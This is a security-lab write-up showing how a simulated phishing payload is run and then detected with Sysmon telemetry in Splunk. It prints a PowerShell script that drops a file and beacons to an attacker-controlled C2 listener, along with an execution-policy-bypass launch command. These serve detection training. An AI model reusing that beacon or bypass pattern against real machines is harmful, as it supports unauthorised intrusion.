# Exercise 2: Phishing Payload Execution

## Summary

I simulated a phishing payload being executed on the Windows target — the kind of attack that doesn't exploit a vulnerability, but relies on a user opening a malicious file. The payload ran a script that spawned a process, dropped a file, and beaconed back to an external host (Kali, standing in for an attacker's C2 server). I detected the execution using Sysmon process-creation telemetry in Splunk.

**MITRE ATT&CK mapping:** T1566 — Phishing (Initial Access), T1059 — Command and Scripting Interpreter (Execution)

## Environment

| Machine | Role | IP |
|---|---|---|
| Kali Linux | Attacker / C2 listener | 192.168.51.3 |
| Windows 10 Pro (VM) | Target | 192.168.51.10 |
| Host laptop | SIEM (Splunk) | 192.168.51.1 |

## Simulated payload

A script (`invoice.ps1`) was placed in `C:\Users\Public\`, standing in for a malicious attachment a victim might open. It performs three things a real phishing payload commonly does:

```powershell
# Simulated phishing payload
Write-Host "Opening invoice..."
Start-Process calc.exe
New-Item -Path "$env:TEMP\dropped_file.txt" -ItemType File -Force
Invoke-WebRequest -Uri "http://192.168.51.3:8000/beacon" -UseBasicParsing -TimeoutSec 2 -ErrorAction SilentlyContinue
```

- Spawns a child process (`calc.exe` stands in for real malware)
- Drops a file in a temp directory (simulates a dropped payload artifact)
- Beacons out to an external host (simulates command-and-control callback)

## Execution

A listener was started on Kali to represent the attacker's C2 server:

```
sudo python3 -m http.server 8000
```

The payload was then executed on the Windows VM the way a victim would trigger it — by running the script directly:

```
powershell.exe -ExecutionPolicy Bypass -File C:\Users\Public\invoice.ps1
```

Kali's listener logged the incoming callback, confirming the beacon succeeded:

```
192.168.51.10 - - [19/Dec/2026 22:33:12] "GET /beacon HTTP/1.1" 404 -
```

(The 404 is expected — the simple listener has no real `/beacon` endpoint. What matters is that the outbound connection from the victim machine reached the attacker machine.)

## Detection

Sysmon's process-creation telemetry (Event ID 1) captured the full parent-child process chain:

**Search used:**
```
index=windows host=WIN10-TARGET sourcetype="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" "ExecutionPolicy Bypass"
```

![Sysmon process creation event](screenshots/03-sysmon-detection.png)

This revealed the key indicator analysts look for: a legitimate-looking process (`calc.exe`) spawned by PowerShell running with `-ExecutionPolicy Bypass`, from a script located in a non-standard path (`C:\Users\Public\`) — not something normal software does.

## Detection logic

Since this Sysmon sourcetype doesn't auto-extract fields like `Image` or `ParentCommandLine`, I pulled them out of the raw XML with `rex`:

```
index=windows host=WIN10-TARGET sourcetype="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" "ExecutionPolicy Bypass"
| rex field=_raw "Image'>(?<ChildProcess>[^<]+)"
| rex field=_raw "ParentCommandLine'>(?<ParentCommandLine>[^<]+)"
| table _time ChildProcess ParentCommandLine
```

**Result:**

| Time | Child Process | Parent Command Line |
|---|---|---|
| 09:02:39 | C:\Windows\System32\calc.exe | powershell.exe -ExecutionPolicy Bypass -File C:\Users\Public\invoice.ps1 |
| 09:02:33 | powershell.exe | powershell.exe |

![Detection table](screenshots/04-detection-table.png)

In a production SOC, this logic would become a scheduled alert: flag any process whose parent command line contains `-ExecutionPolicy Bypass`, especially when the script path is outside standard application directories.

## Indicators of Compromise (IOCs)

| Type | Value |
|---|---|
| Malicious script path | C:\Users\Public\invoice.ps1 |
| Execution flag | -ExecutionPolicy Bypass |
| Dropped file | %TEMP%\dropped_file.txt |
| C2 callback destination | 192.168.51.3:8000/beacon |
| Parent process | powershell.exe |
| Child process | calc.exe (stand-in for real payload) |

## Recommendation

- Block or restrict PowerShell execution policy bypass via Group Policy / AppLocker, especially for scripts launched from user-writable directories (Public, Temp, Downloads).
- Alert on PowerShell processes with `-ExecutionPolicy Bypass`, `-EncodedCommand`, or `-WindowStyle Hidden` in the command line.
- Monitor outbound connections from endpoints to unfamiliar external IPs shortly after a script execution event (beacon correlation).
- User training: phishing attachments remain one of the most common initial access vectors, and technical controls alone don't stop every click.

## Challenges faced (and fixed)

- Sysmon's XML-based sourcetype doesn't auto-extract fields like `Image` or `CommandLine` the way `WinEventLog:Security` does — field-based searches (`Image=*powershell*`) silently returned nothing. Switched to raw text search combined with `rex` field extraction to reliably pull data out of the XML.
- `EventCode=1` as an explicit filter unexpectedly excluded valid results on this sourcetype — dropped it in favor of searching on distinctive text within the event instead, which proved more reliable for this log format.

This is a real lesson in SOC work: not every log source is equally well-parsed, and knowing how to extract data from raw/unstructured logs is as important as knowing the attack techniques themselves.
